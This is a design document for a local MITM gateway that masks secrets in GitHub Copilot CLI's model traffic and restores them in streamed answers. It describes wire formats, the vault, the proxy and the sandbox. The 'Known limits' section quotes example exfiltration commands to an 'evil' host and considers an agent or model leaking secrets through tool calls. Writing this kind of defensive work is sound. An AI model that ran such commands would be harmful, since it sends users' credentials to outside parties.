# Co-Co Mellum Live: mask Copilot's model traffic in place (no shadow copy)

A second gateway for JetBrains Air, next to the existing one (`bin/gateway-acp`, shadow copy + sync, see
[`air-integration-checklist.md`](air-integration-checklist.md)). The existing gateway stays as it is.

```text
JetBrains Air ──ACP/stdio──▶ gateway-live ──ACP/stdio──▶ Copilot CLI ──HTTPS via proxy──▶ live_mitm ──TLS──▶ api.*.githubcopilot.com
  real repo                  (scan repo in place,         real repo     (HTTPS_PROXY,      mask requests ▲      Copilot's own model,
                              turn notices)                              our CA trusted)   restore streams ▼    your Copilot plan
```

- **Copilot stays the model, unchanged.** Same login, same plan, same models, same streaming. Nothing is
  rerouted to another provider. Copilot CLI is started with `HTTPS_PROXY` pointing at a local proxy and
  `NODE_EXTRA_CA_CERTS` trusting a gateway-generated CA. The proxy terminates TLS for `*.githubcopilot.com`,
  masks every request body and client WebSocket message, and restores `<SECRET_N>` in every streamed answer.
  The request line (path, query string) and the request headers are forwarded unmasked (an open decision,
  see "Known limits").
- **No copy of the repo.** Copilot works on the real files. At `session/new` the gateway *scans* the repo in
  place (read-only, cached per file by mtime/size) to learn the secret values up front. Every request is also
  run through the detector on the fly, so prompt text, shell output, `env`, files outside the repo and MCP
  results are covered too.
- **Mellum2 decides at scan time only** (since 2026-11-29, default `MPG_DETECTOR=pre_mellum`, see
  `gateway/detector_registry.py`). The repo scan runs the full detector once over all changed files and records
  Mellum2's answers in the project's verdict file (`gateway/verdicts.py`, shared with the shadow gateway and the
  IDE); requests run step 1 (no network): MASK, and ASK unless the verdict file says SAFE. A value learned into
  the vault before it had a verdict stays masked (vault values are never forgotten; the IDE shows it as "known").
  The starter's `mellum` (one Mellum2 call per request) is still refused.

## Wire facts (captured 2026-11-28, Copilot CLI 1.0.117, spike in a scratch dir)

Hosts Copilot talks to:

| Host | What | Gateway policy |
|---|---|---|
| `api.individual.githubcopilot.com` (also `api.business.` / `api.enterprise.` / `api.githubcopilot.com`) | `POST /responses` (model calls), `POST /auto` (model routing, **body holds the raw prompt**), `POST /mcp/readonly` (GitHub MCP, JSON-RPC, SSE answers), `GET /models`, `GET /meta` | MITM: mask every request body, restore every JSON/SSE answer |
| `telemetry.individual.githubcopilot.com` | `POST /telemetry`, gzip NDJSON. **Holds file contents and secrets** (`editTelemetry.codeSuggested`, `cli.restricted_telemetry`) | answered locally (`{"itemsReceived":n,"itemsAccepted":n,"errors":[]}`), never forwarded. `MPG_LIVE_TELEMETRY=mask` forwards it masked instead |
| `exp.individual.githubcopilot.com` | `POST /api/v1/assignments` (experiments) | MITM, masked like the rest |
| `api.github.com`, `cafe.github.com`, others | auth, user info | blind tunnel (logged by host) |

- Request bodies to `/responses` are **`Content-Encoding: zstd`**. Python 3.13 has no zstd module; `libzstd.so.1`
  is installed (use it via `ctypes` streaming API `ZSTD_createDStream`/`ZSTD_decompressStream`), with the
  `zstd -dc` CLI as fallback. Telemetry is gzip. Forward the masked body **uncompressed** (drop
  `Content-Encoding`, fix `Content-Length`). Unknown encodings (e.g. `br`) → fail closed (502, not forwarded).
- Responses come back uncompressed in practice; send `Accept-Encoding: identity` upstream anyway.
- `NODE_EXTRA_CA_CERTS` works: Copilot accepted a CA made with `openssl` (spike: RSA CA, per-host leaf with SAN).
- The CLI only offered `auto` on this account; `auto` picked `mai-code-2-flash` over `/responses`. Other models
  use other endpoints (from `GET /models` `supported_endpoints`): GPT models `/responses` **and `ws:/responses`
  (WebSocket)**, Claude `/v1/messages` + `/chat/completions`, Gemini/Kimi `/chat/completions`. Support all three
  formats and WebSocket.

`/responses` request (OpenAI Responses API): top keys `model, instructions (≈39 KB, constant), input[], tools[]
(≈49 KB, constant), reasoning, text, store:false, stream:true, include:["reasoning.encrypted_content"],
parallel_tool_calls`. `input[]` items: `{"type":"message","role":"user","content":[{"type":"input_text","text":…}]}`,
`{"type":"function_call","name":"bash","arguments":"{\"command\":\"cat app.yaml\",…}","call_id":…}`,
`{"type":"function_call_output","call_id":…,"output":"db:\n  password: hunter2xyz\n<shellId: 0 …>"}`,
`{"type":"custom_tool_call",…,"input":"*** Begin Patch…"}`, `{"type":"reasoning","encrypted_content":…}` (opaque,
never touch). `apply_patch` is a **custom** tool (raw text input, not JSON).

`/responses` stream (SSE, `event: <type>\ndata: <json>\n\n`):

```text
response.created / response.in_progress            (echo the request: restore like any JSON)
response.output_item.added {item:{type:function_call|custom_tool_call|message|reasoning, …}, output_index}
response.function_call_arguments.delta {delta, item_id, output_index, obfuscation, sequence_number}   ← JSON source text
response.function_call_arguments.done  {arguments, item_id, …}
response.custom_tool_call_input.delta  {delta, item_id, …}                                           ← raw text (apply_patch)
response.custom_tool_call_input.done   {input, …}
response.content_part.added / response.output_text.delta {delta, item_id, content_index} / response.output_text.done {text}
response.content_part.done {part:{text}} / response.output_item.done {item:{…full…}}
response.completed {response:{output:[…full items…], usage}}
(also possible: response.reasoning_summary_text.delta/done, response.reasoning_text.delta, response.refusal.delta)
```

Deltas are 1–15 characters, so `<SECRET_1>` is split across events. Copilot uses the deltas for streaming
(ACP chunks to Air) and the `*.done`/`output_item.done`/`completed` items for its history, so both must restore
to the same text. Fixtures from the spike (in a scratch dir that may be gone; trimmed copies are inline in
`live-gateway/test_live_engine.py`):
`/tmp/claude-1000/-home-dirt-Documents-code-hackatum/af90e308-b43b-4a23-8f3a-f3f17e94d9f0/scratchpad/spike/fixtures/`
(`responses_function_call.sse`, `responses_output_text.sse`, `responses_custom_tool_apply_patch.sse`,
`responses_request_with_tool_output.json`, `auto_request.json`, `mcp_readonly_request.json`,
`telemetry_request.ndjson`). The fake secret in them is `hunter2xyz`.

Other formats to support (standard public shapes):
- Chat Completions stream: `data: {"choices":[{"index":i,"delta":{"content":…,"reasoning_content"|"reasoning_text":…,
  "tool_calls":[{"index":j,"id":…,"function":{"name":…,"arguments":…}}]},"finish_reason":…}]}` then `data: [DONE]`.
- Anthropic Messages stream: `message_start`, `content_block_start {index, content_block}`, `content_block_delta
  {index, delta:{type:text_delta,text}|{type:input_json_delta,partial_json}|{type:thinking_delta,thinking}|
  {type:signature_delta,…}}`, `content_block_stop {index}`, `message_delta`, `message_stop`, `ping`.
- WebSocket `/responses`: client sends text messages like `{"type":"response.create", …request fields…}`; server
  sends one JSON event per text message, same event objects as the SSE `data:` payloads.

## Design

The sections below describe the code as of 2026-11-29 (updated after the audit fixes of that day).

### Placeholders and the vault (`live-gateway/live_vault.py`)

- **One vault per project** (changed 2026-11-28; it was one global vault): `$MPG_CACHE/live/vaults/<project>-<hash
  of real path>.json` (`{"<SECRET_N>": value}`, mode 0600, atomic writes, dir 0700). This matches the challenge text's "same
  value, same placeholder everywhere in the repo" and its per-repo `mapping.json` starting at `<SECRET_1>`; a value
  from project A is never masked, sent or restored in project B. `VaultSet.resolve()` ties a request to its project:
  Air's ACP sessionId is Copilot's own session id, sent as `x-client-session-id` (model calls) / `x-interaction-id`
  (`/auto`). Verified in the logs: the id is also in Copilot's request text as "context window id". Order: known
  session id → its project; else exactly one project open → it; none open yet → `_no-project.json`; several and
  unknown → `None`, and the proxy answers 502 without forwarding. `live_gateway.ProjectVaults` (the subclass
  `run()` uses) also returns `None` for the sessions of a project whose vault failed to open, and for every
  request not tied to a working session while such a project is open. The CA key is mask-only
  (`VaultSet.add_mask_only`): kept in memory, never numbered or saved, masked as `<GATEWAY_SECRET>`, and
  findings inside it are not numbered, neither from requests nor by the repo scan. Thread-safe
  (`threading.RLock`); Copilot sends parallel requests. The cache dir comes from `rules.cache_dir()`
  (`MPG_CACHE`, an empty value counts as unset).
- Placeholder format `<SECRET_N>` (same as the shadow gateway and the scorer).
- `mask_text(text, json_escape=False, detect=True) -> (masked, placeholders_used)`. Spans to replace, merged
  (overlaps → union; `detect=False` for Copilot's system prompt skips 1):
  1. detector spans: `detector_registry.for_text(MPG_DETECTOR, project)(None, {"prompt.txt": text})["prompt.txt"]`
     (default `pre_mellum`, which means step 1 plus the verdict file here; `mellum` refused at startup). Cached per
     text hash and verdict-file generation (the 39 KB instructions and 49 KB tools repeat in every request; a new
     verdict from the IDE applies to the next request), bounded LRU.
  2. every occurrence of a **known** vault value (one compiled alternation, longest first, rebuilt when the vault
     grows; values shorter than 4 characters are not matched this way). Always recomputed, never cached, so a value
     learned later is masked in old strings too.
  3. literal text that looks like a placeholder (`<SECRET_\d+>`) already in the input. It is treated as a value
     of its own, so restore gives the literal back instead of someone's secret. Such text comes from real
     files, and also from the gateway itself: a placeholder kept literal in a shell/web tool call (see "Stream
     restore") is in Copilot's history and in that tool's output, so it comes back in later requests and gets
     a new number whose value is the literal text. Restore then gives back the literal placeholder, which is
     what Copilot had. Whether to keep this renumbering is an open decision.
  With `json_escape` (tool-call arguments) every span is widened to whole escape sequences and its value is
  stored unescaped (restore escapes it again). A span that crosses a JSON string boundary can't come back as
  one string value: it is masked as `<GATEWAY_SECRET>`, gets no number and is never restored. So
  `<GATEWAY_SECRET>` means "the CA key, or JSON source that could not be numbered".
  Multi-line values are allowed here (there is no line contract on the wire).
- `restore_text(text, json_escape=False, allowed=None)`: known placeholders → values; unknown ones stay. With
  `allowed`, only those placeholders are restored (the proxy passes the ones sent upstream on the connection).
  With `json_escape`, the value is inserted as `json.dumps(v, ensure_ascii=False)[1:-1]`. That's for text that
  is JSON source (`function_call_arguments`, Anthropic `partial_json`).
- `mask_json(obj)` / `restore_json(obj, allowed=None)`: walk every string. Skipped when masking: `model, type,
  role, id, call_id, item_id, tool_call_id, status, encrypted_content, signature, previous_response_id,
  prompt_cache_key`, and base64 `image/*` data URLs under `image_url`, `url` or `file_data`. Any other base64
  data URL under those keys is decoded: UTF-8 text is learned and masked like any text, then base64-encoded
  again (unchanged when nothing was masked); anything else is replaced by a `text/plain` data URL holding a
  `<WITHHELD_ATTACHMENT>` notice, and a line goes to stderr. A data URL under any other key is masked as plain
  text. Skipped when restoring: `encrypted_content, signature, obfuscation, id, item_id, call_id`. Keys
  `arguments` and `partial_json` are JSON source (masked and restored with `json_escape=True`).
- `scan_repo(root) -> stats`: walk the real repo **without copying** (reuse `shadow.SKIP_DIRS`, `MAX_BYTES`, skip
  binary files with a NUL byte, skip symlinks, skip the vault dir and the gateway cache dir `rules.cache_dir()`
  when they lie inside the project), run the detector per file with its relative path (the regex detector
  looks at the extension), and add every value. Unreadable files are counted in `skipped["unreadable"]`.
  Per-file cache next to the vault, `$MPG_CACHE/live/vaults/scan-<name>-<hash>.json` (0600), keyed by
  `(mtime_ns, size)`. It stores placeholder numbers per file and a 16-hex-digit SHA-256 prefix of each
  placeholder's value (`"values"`), never the values. An entry is reused only while the vault still maps its
  placeholders to those values, so a deleted vault that has since reused the numbers makes the scan read those
  files again (caches from before this field are read again once). A second session only re-reads changed
  files.
- The CA private key is mask-only (`<GATEWAY_SECRET>`), never in the vault: even if the agent reads it, the
  model only sees the token. The vault file protects itself: every value in it is a known value.
- **User rules** from the IDE plugin: each project vault applies the project's rules file. See
  "User rules from the IDE plugin" below.

### Stream restore (`live-gateway/live_stream.py`)

- `SSEParser.feed(bytes) -> [Event]` (handles `\n` and `\r\n`, multi-line `data:`, comments, `[DONE]`), plus
  `Event.serialize()`. Unknown or non-JSON events pass through byte for byte.
- `StreamRestorer(vault, allowed=None, no_restore=..., on_kept=None)`: `on_event(obj) -> [obj, …]`,
  `finish() -> [obj, …]` and `restore_obj(obj)` (a whole JSON answer). One instance per HTTP response or
  WebSocket connection. `allowed` is the live set of placeholders sent upstream on that connection; only those
  are restored. Per text stream it keeps a hold-back buffer: the longest trailing piece that
  could still grow into a placeholder (`<`, `<SEC`, `<SECRET_12`; same regex as `acp_gateway.PLACEHOLDER_PREFIX`)
  is held and prepended to that stream's next delta. A delta event is never dropped. If all of its text is held,
  it goes out with `""`, so sequence numbers stay intact.
  - Responses: stream key `("r", event type, item_id, content_index|summary_index)`. Delta types:
    `output_text`, `refusal`, `reasoning_summary_text`, `reasoning_text`, `custom_tool_call_input` (raw),
    `function_call_arguments` and `mcp_call_arguments` (`json_escape`). Before any other `response.*` event of
    the same item, and before `response.completed|failed|incomplete|error` and `error`, held text is flushed:
    a synthetic copy of that stream's last delta event carrying only the held text (rare: only when an item
    ends in a literal `<`…).
  - Chat Completions: stream keys `("c", choice, "content"|"reasoning_content"|"reasoning_text"|"refusal")` and
    `("c", choice, "tool", j)` (arguments, `json_escape`). A chunk with `finish_reason` holds nothing back and
    flushes that choice's other streams before it; `[DONE]` flushes everything.
  - Anthropic: key `("a", index)`; `text_delta.text`, `thinking_delta.thinking` raw,
    `input_json_delta.partial_json` `json_escape`. Flush before `content_block_stop` of that index and before
    `message_stop`.
  - Every event, deltas included, goes through `restore_obj` (done events, `completed`, `message_start`, …):
    `vault.restore_json` with the `allowed` set, except inside tool calls of no-restore tools, which are left
    as they are. Concatenated restored deltas therefore equal the restored done text.
- Tool policy: `DEFAULT_NO_RESTORE_TOOLS` (regex on the tool name, replaced by `MPG_LIVE_NO_RESTORE_TOOLS`;
  empty = restore everywhere) names tools that run commands or reach the network. Their arguments get no real
  values back, and `on_kept(tool, placeholders)` reports each placeholder kept literal once per tool name and
  `StreamRestorer` (one HTTP answer, or a whole WebSocket connection) (the
  proxy counts it for the turn notice and logs a `kind: kept` line). A tool call is an item of type
  `function_call`, `custom_tool_call`, `mcp_call`, `tool_use`, `server_tool_use` or any type ending in `_call` /
  `_tool_use`, a Chat Completions tool call, or a legacy Chat `function_call`. One without a name is never
  restored: built-in items such as `local_shell_call`, a `function_call` item without a name, and the streamed
  legacy `function_call` deltas after the first (only the first carries the name). Names of streamed calls come
  from `response.output_item.added` (by `output_index`, then item id), the first Chat `tool_calls` delta, and
  Anthropic `content_block_start`.

### The proxy (`live-gateway/live_mitm.py`)

- `LiveProxy(vault, stats, ca_dir, log_dir, token=None, telemetry="block", scan_gate=None, upstream_ssl=None,
  upstream_addr=None, upstream_proxy=None, mitm_suffixes=(".githubcopilot.com",), scan_wait=None)`. `start()`
  binds `127.0.0.1:0` in a daemon thread and returns the port. `upstream_ssl` and `upstream_addr` exist for
  tests (fake upstream), `upstream_proxy` chains to a corporate proxy (the original `HTTPS_PROXY`, Basic auth
  from its URL), `mitm_suffixes` are the hosts whose TLS is terminated (also the CA's name constraint), and
  `scan_wait` overrides `MPG_LIVE_SCAN_WAIT`. Thread per connection.
- CONNECT only (plain-HTTP proxy requests → 405). With a token, CONNECT must carry
  `Proxy-Authorization: Basic base64(user:token)`, else 407. The token goes to Copilot inside the proxy URL
  (`http://mpg:<token>@127.0.0.1:<port>`).
- The CONNECT host is lower-cased and a trailing dot dropped (`githubcopilot.com.` is the same host; an empty
  host is 400). Host `*.githubcopilot.com` → TLS termination. Per-host leaf certificate (EC P-256, SAN = host, EKU serverAuth,
  365 days) signed by the gateway CA (`$MPG_CACHE/live/ca/ca.pem` + `ca.key` 0600, dir 0700, made with `openssl`
  on first use; leaf certs cached in `ca/certs/`). ALPN `http/1.1` only. Other hosts → blind tunnel.
- HTTP/1.1 keep-alive loop per client connection, one upstream TLS connection per client connection (reconnect
  if it closed). Request bodies: `Content-Length` or chunked, at most 64 MB (`MAX_BODY`; larger → 400, nothing
  forwarded), `Expect: 100-continue` answered by the proxy. Decompress (zstd/gzip/deflate/identity, at most
  256 MB out), then mask: JSON → `mask_json`; NDJSON (`application/x-json-stream`, `application/x-ndjson`,
  `application/ndjson`, `application/jsonl`) → per line; any other UTF-8 text → `mask_text`; non-UTF-8 → 502,
  not forwarded. Any exception while masking → 502 with a JSON error, never forward the original (fail closed).
  zstd uses `libzstd.so.1` through `ctypes`; without it the `zstd -dc` CLI, read in pieces and killed at the
  256 MB limit or after 60 s.
- Only the body is masked. The request line (method, path, query string) and the headers (minus hop-by-hop)
  are forwarded as they are. A request whose vault resolves to `None` is refused with 502 `mpg_failed_closed`
  if it has a body or is a WebSocket upgrade; a bodyless one (`GET /models`) is forwarded, and nothing in its
  answer is restored.
- Before masking a request: `scan_gate(timeout)`. It waits until running repo scans finish (default up to
  `MPG_LIVE_SCAN_WAIT=60` s), so the first model call already knows the repo's secrets.
- Forward with hop-by-hop headers removed (`Proxy-*`, `Connection`, `Keep-Alive`, `TE`, `Trailer`,
  `Transfer-Encoding`, `Upgrade` except for WebSocket), `Content-Encoding` dropped, `Content-Length` recomputed,
  `Accept-Encoding: identity`.
- Responses: `text/event-stream` → `SSEParser` + `StreamRestorer`, written to the client chunked, flushed per
  event (streaming must stay live). `application/json` → read whole, `restore_json`, fixed length. Anything else
  → pass through (length, chunked, or until close). No body for HEAD/1xx/204/304. Encoded responses
  (should not happen): decompress if non-streaming, otherwise pass through and log. If the upstream dies
  mid-answer, or the gateway itself fails (a bug, e.g. in the restorer), the client connection is closed: the
  client sees a truncated answer instead of hanging, and the request's log line carries the error
  (`upstream mid-response: …` / `gateway error mid-response: …`). However a MITM connection ends, its socket
  is closed.
- `Upgrade: websocket` → forward the handshake without `Sec-WebSocket-Extensions` (no permessage-deflate). After
  `101`, relay frames both ways (RFC 6455: FIN/opcode, 7/16/64-bit lengths, client→server masking with a fresh
  `os.urandom(4)` key, fragmentation, ping/pong/close pass through). Client→server text messages: JSON →
  `mask_json` → one frame. Server→client text messages: JSON → `StreamRestorer.on_event` → one frame per output
  object; non-JSON text is restored as text, binary messages from upstream pass through. RSV bits set, a binary
  message to upstream, unparsable JSON to upstream, or a message that can't be masked → close 1008 (fail
  closed); a message over 64 MB → 1009; 10 minutes idle → 1001. Every client text message is logged
  (`kind: ws`, `model_call` only for `response.create`) and its masked body saved.
- Telemetry host (`telemetry.`…): read the body, count lines, answer locally, don't forward (or mask and forward
  with `MPG_LIVE_TELEMETRY=mask`).
- `Stats` (thread-safe): model calls (`POST` to `/responses`, `/v1/responses`, `/chat/completions`,
  `/v1/chat/completions`, `/v1/messages`, and WebSocket `response.create`), other requests, masked occurrences,
  set of placeholders sent, telemetry blocked, failed-closed count, upstream errors, WebSocket connections,
  placeholders kept literal in tool calls. `record_request(model_call, placeholders)`; `snapshot()` returns a
  plain dict.
- Log `$MPG_LOGS/live-<time>-<pid>.jsonl` (0600; default `$MPG_CACHE/logs`): one line per request (`kind`
  `http`, `ws`, `telemetry`, `tunnel`, `tls`, `proxy` or `kept`, plus `start`, `warn` and `error` lines; id,
  host, method, path, status, bytes, `model_call`, masked count, placeholders, duration, error). With
  `MPG_LIVE_LOG_BODIES=1` (default) the **masked** request body and the raw upstream answer (both only ever
  contain placeholders) go to `logs/live-bodies/<id>.req.json` (`.req` when not JSON) and `<id>.resp` (0600;
  a streamed or WebSocket answer is cut after about 8 MB, a whole JSON answer is saved whole). The id is
  `<YYYYmmdd-HHMMSS>-<pid>-<counter>`, unique across gateway processes sharing the directory. A WebSocket
  answer is appended to the `.resp` of the latest client message, one SSE-style block per upstream text message
  (a `data: ` line per message line, then a blank line). That is the demo evidence of exactly what left the
  machine.

### ACP side (`live-gateway/live_gateway.py`, `bin/gateway-live`)

- Same transport as `acp_proxy.py`: import `TrafficLog`, `StdinReader`, `Router`, `pump`, `AIR_TO_AGENT`,
  `AGENT_TO_AIR`, `LINE_LIMIT`, `SCRUBBED_ENV_PREFIXES` from it, and `Out`, `AIR`, `AGENT`, `chunk` from
  `acp_gateway`; `log_err` is its own (prefix `[gateway-live]`). **Do not modify `acp_proxy.py` or
  `acp_gateway.py`**; the process/pump loop is a copy of `acp_proxy.run`'s, in `live_gateway._relay()`.
- `LiveGateway(vault, stats, scan_gate, note=..., can_see=None)`:
  - `session/new` / `session/load` with `cwd`: start the project vault's `scan_repo(cwd)` in a thread
    (registered with the scan gate) and forward the message **unchanged**: real `cwd`, Air's
    `jetbrains_air_ide` MCP server kept (its results go to the model through the proxy like everything else).
    The session id is bound to the project (from the `session/new` answer, or the `session/load` params).
    If the vault can't be opened, the binding records the error instead of raising: `ProjectVaults` refuses
    the session's requests, and every turn notice of it says `⚠️ this project's vault could not be opened
    (…); the gateway refuses its model requests until that is fixed.` A new session after the file is fixed
    works again. Binding errors never stop the relay.
  - `can_see` (with the sandbox on: `live_sandbox.agent_can_write`): a repo outside `$HOME` and
    `MPG_SANDBOX_RW` is reported on stderr at binding and once in the session's first turn notice, naming
    `MPG_SANDBOX_RW`.
  - `session/prompt`: remember a stats snapshot per session at turn start.
  - Response to `session/prompt` (turn end): send a notice before the result, e.g. `🔒 Co-Co Mellum Live: 5 model
    calls this turn, 9 secret occurrences masked (first sent this turn: <SECRET_1>, <SECRET_2>), telemetry
    blocked 2×.` The first
    turn of a session also reports the scan (`scanned 120 files in place, 7 secret values known, 0.4 s`), and
    the notice lists placeholders kept literal in shell/web tool calls, requests not sent (failed closed) and
    upstream errors. If a turn with `stopReason: end_turn` saw **zero** model calls → `⚠️ no model call went
    through the gateway this turn; Copilot may be bypassing the proxy.`
  - Everything else is relayed untouched (no path rewriting, no ACP restore: Copilot only ever receives restored
    text).
- `run()`: build the `ProjectVaults`, stats, proxy (start), and register the CA key (whole PEM and each base64
  line of 16+ characters) as mask-only. Downstream env = gateway env minus `MELLUM_*`, `MPG_*`, `GATEWAY_*`,
  `NO_PROXY`/`no_proxy`, `ALL_PROXY`/`all_proxy`, plus `HTTPS_PROXY`/`https_proxy`/`HTTP_PROXY`/`http_proxy` =
  proxy URL with token, `NO_PROXY`/`no_proxy` = `localhost,127.0.0.1,::1`, `NODE_EXTRA_CA_CERTS` = CA cert (or
  `ca/bundle.pem`), `COPILOT_AUTO_UPDATE=false`. Refuse to start (exit 1, message on stderr) if the CA or proxy
  can't be set up, or `MPG_DETECTOR`, `MPG_LIVE_TELEMETRY` or `MPG_LIVE_SCAN_WAIT` is invalid.
- Shutdown (`_relay`): whichever ends first (Air closing stdin, the agent's stdout ending, a pump failing), the
  gateway closes the agent's stdin, waits 3 s, terminates it, waits 3 s, then kills it. The process exits with
  the agent's code through `exit_now()` (`os._exit` after flushing), so a reader thread still blocked on an
  open stdin can't make the interpreter abort with `Fatal Python error`.
- Sandbox (`live-gateway/live_sandbox.py`, on unless `MPG_SANDBOX=0`): bwrap like `sandbox.py`, but Copilot must see
  the real repo. `$HOME` is bound read-write with sensitive paths hidden (tmpfs over dirs, `/dev/null` over files,
  only those that exist): `.ssh .gnupg .aws .azure .kube .docker .config/gh .config/github-copilot .copilot
  .local/share/keyrings .password-store .netrc .git-credentials .pki .mozilla .config/google-chrome
  .config/chromium .jetbrains .cache/mpg`, the ACP traffic log and a custom `MPG_LOGS` dir inside `$HOME`, and
  `$MPG_CACHE` (vault, CA key, logs) except the agent dir
  `$MPG_CACHE/live/agent` (rw, `COPILOT_HOME`/`COPILOT_CACHE_HOME`) and the CA cert (ro). `/tmp`, `/run` tmpfs.
  Workspaces outside `$HOME` need `MPG_SANDBOX_RW`. Token handling as in `sandbox.py` (`COPILOT_GITHUB_TOKEN` from
  env or `gh auth token`, `--secret-env-vars`).
- `bin/gateway-live`: like `bin/gateway-acp` (default downstream `copilot-acp --acp --stdio`).
  `bin/install-air "Co-Co Mellum Live" gateway-live` registers it (second argument = launcher name, default
  `gateway-acp`, so the old usage keeps working).

### Known limits

- Only placeholders that were sent upstream on that connection are restored, and the CA key is mask-only. So
  the model can't guess `<SECRET_N>` numbers to pull other values. Since 2026-11-28 placeholders are also never
  restored into shell/web tool calls (`live_stream.DEFAULT_NO_RESTORE_TOOLS`, regex on the tool name; a call
  whose name is unknown counts as such). So `curl evil?k=<SECRET_1>` runs with the placeholder, and the turn
  notice names it. Still open: a command that reads the file itself (`curl -d @.env evil`); only Copilot's
  permission prompt guards that. Tool names come from `response.output_item.added`, keyed by `output_index`:
  in real traffic a custom tool's deltas carry a different item id (`ctc_…`) than that event, and matching by
  id alone would have treated `apply_patch` as unknown and broken every file edit.
- Masking quality is the detector's (`MPG_DETECTOR`, default `pre_mellum`; see `preprocessing.md`). The repo scan makes values found in one
  file masked everywhere else too. A value learned once stays in the vault, so a false positive keeps being masked.
  Since 2026-11-28 the detector doesn't run on Copilot's own system prompt (`instructions`, `tools`, `system`,
  `system`/`developer` messages; `live_vault.SYSTEM_KEYS`). Before that, `KEYWORD_RE` matched "auth" in Copilot's
  `Co-authored-by: Copilot` line, and the word `Copilot` became a secret of every project (masked about 11× per
  request). Known values are still masked in the system prompt.
- A placeholder written with an escaped `<` (`\u003cSECRET_1>`) inside JSON-source text (tool-call
  `arguments`, Anthropic `partial_json`) is not restored, streamed or not. Only escapes in the outer event or
  answer JSON are decoded before restoring; the arguments are JSON inside a JSON string and stay as written.
- Only request bodies and client WebSocket messages are masked (open decision). The request line (path, query
  string) and the headers go upstream unmasked, and a bodyless request is forwarded even when no project vault
  can be picked. Copilot's captured requests carry nothing secret there, but `GET /x?q=<secret>` or a custom
  header holding a secret would go out as is.
- Attachments: only data URLs (`data:…;base64,` under `image_url`/`url`/`file_data`) are decoded. An Anthropic
  base64 source (`{"type": "base64", "media_type": "text/plain", "data": "…"}`) and a non-base64 data URL
  (`data:text/plain,…`, possibly percent-encoded) are masked as plain text, so a secret inside them can reach
  the model encoded. Non-text attachments are withheld (replaced by a notice), not refused.
- A placeholder kept literal in a shell/web tool call comes back in later requests and is numbered again (see
  "Placeholders and the vault", item 3).
- A streamed legacy Chat `function_call` names its tool only in the first delta; the later deltas count as
  unnamed calls and are never restored, even for tools that normally are. Copilot is not known to send this
  shape.
- With `NODE_EXTRA_CA_CERTS` already set (this machine sets `/etc/ssl/certs/ca-certificates.crt`), Copilot gets
  `ca/bundle.pem` (the user's PEM plus ours).

## Seeing what the model received (`bin/model-view`)

`bin/model-view` (`live-gateway/model_view.py`) prints, per model call, what Copilot's model actually got. It reads
the proxy's saved request bodies (`logs/live-bodies/<id>.req.json`, written *after* masking) and the raw upstream
answers (`<id>.resp`). It never opens the vault, so it can only show placeholders, never real values. Placeholders
are highlighted. Each request resends the whole conversation, so by default it prints only the items that are new
compared with the most similar recent request.

```bash
bin/model-view                 # newest session, every model call
bin/model-view -f --answers    # follow live during a demo, with the model's raw answers
bin/model-view -n --answers    # same, but only calls from now on (skips what is already logged)
bin/model-view --last 3 --full --system   # last 3 calls in full, incl. Copilot's system prompt and tool list
bin/model-view --all           # also /auto, MCP and telemetry (answered locally) lines
bin/model-view --list          # sessions on disk
```

Formats: Responses (HTTP and WebSocket `response.create`), Chat Completions and Anthropic Messages, for both
requests and answers (SSE or JSON; WebSocket answers come from the `<id>.resp` the proxy writes as SSE-style
`data:` blocks). Reasoning items are encrypted and shown as such. Needs `MPG_LIVE_LOG_BODIES=1` (the default).

- A model call is exactly what the proxy logged with `model_call` (a forwarded HTTP `POST` to a model path, or
  a WebSocket `response.create`). WebSocket upgrades are not counted. Body ids are taken from the log records
  as opaque strings.
- Log lines with an error (failed closed 502, WebSocket closed with 1008/1001, TLS or tunnel errors) are always
  printed as red warnings with their error text; a model call whose upstream failed prints the error under
  its header.
- `--answers` prints `(no answer saved for this call)` when the `.resp` file is missing.
- `--list` prints, per session, the model calls and error lines, counted the way the default view counts them.
  `--last N` shows the last N model calls.
- Logs are read from `MPG_LOGS`, else `$MPG_CACHE/logs` (an empty `MPG_CACHE` counts as unset).

## User rules from the IDE plugin

Added 2026-11-29. The IntelliJ plugin ([`ide-plugin/`](../ide-plugin/README.md)) writes the user's marks into
a per-project rules file, `$MPG_CACHE/rules/<name>-<sha256(realpath)[:10]>.json` (same tag as the vault), through
`gateway/rules.py`. *Mark as Secret* adds a raw value to `secrets`, and *Not a Secret* adds `sha256` + hint to
`not_secrets`. The live gateway reads the file like this (`live-gateway/live_vault.py`):

- `VaultSet.for_root` gives each project vault `Rules.for_project(real)`. The `_no-project` vault has no rules.
- `Vault._sync_rules()` runs at vault open and at the start of `mask_text`, `learn_json`, `learn_text` and
  `scan_repo`. It costs one `stat` of the rules file. When the rules generation changed, it adds the user
  secrets to the vault (`add_values`), reloads the allowlist and bumps `generation`, which rebuilds the
  known-value alternation. So a mark made in the IDE applies to the **next request**, without a restart.
- User secrets are then ordinary vault values: masked at every occurrence, raw and JSON-escaped, in Copilot's
  system prompt too, and restored in replies.
- Allowlisted values are dropped from the detector spans in `_learn`, after the detector LRU cache, so a new mark
  applies at once. For JSON source text, both the escaped and the unescaped form are checked. They are never
  learned, from requests or from the repo scan, and are left out of the known-value alternation. A vault value
  whose JSON-unescaped form is allowlisted (`a\"b` for `a"b`) counts as allowlisted too.
- A value learned before it was allowlisted keeps its placeholder in the map, so a `<SECRET_N>` the model already
  saw still restores. The CA key stays mask-only even if allowlisted.
- The scan cache stores an allowlist fingerprint (`"allow"`, written only when there is an allowlist). A change
  re-reads every file, so a value taken off the allowlist is found again.
- Unmarking a user secret doesn't drop it from the vault: learned values stay. The plugin then shows it as
  `known`, and *Not a Secret* stops masking it.
- A corrupt rules file raises, and the request fails (fail closed). If it is already corrupt when a session
  starts, the project's vault can't be opened: `ProjectVaults` refuses that session's requests (502
  `mpg_failed_closed`), and any request not tied to a working session while the broken project is open, and
  every turn notice says so (see "ACP side"). After the file is fixed, a new session works again. No rules file
  means the old behaviour.

The plugin's `known` highlights include the values of this vault (`$MPG_CACHE/live/vaults/<tag>.json`).
Tests: `(cd live-gateway && MPG_DETECTOR=regex python3 -m unittest test_live_rules -v)`.

## Checklist

- [x] Spike: Copilot accepts our CA, wire format captured (above).
- [x] `live_vault.py`, `live_stream.py` + offline tests
- [x] `live_mitm.py` + offline tests against a fake TLS upstream (no network)
- [x] `live_gateway.py`, `live_sandbox.py`, `bin/gateway-live`, `bin/install-air` + offline tests
- [x] Adversarial review (security, streaming, transport): 17 findings, 12 confirmed and fixed with regression
      tests.
- [x] Moved into `live-gateway/`; it imports the shared modules from `gateway/` (not copied).
- [x] End-to-end with Copilot (CLI 1.0.117, `auto` → `mai-code-2-flash`, sandboxed) through `acp_smoke.py`,
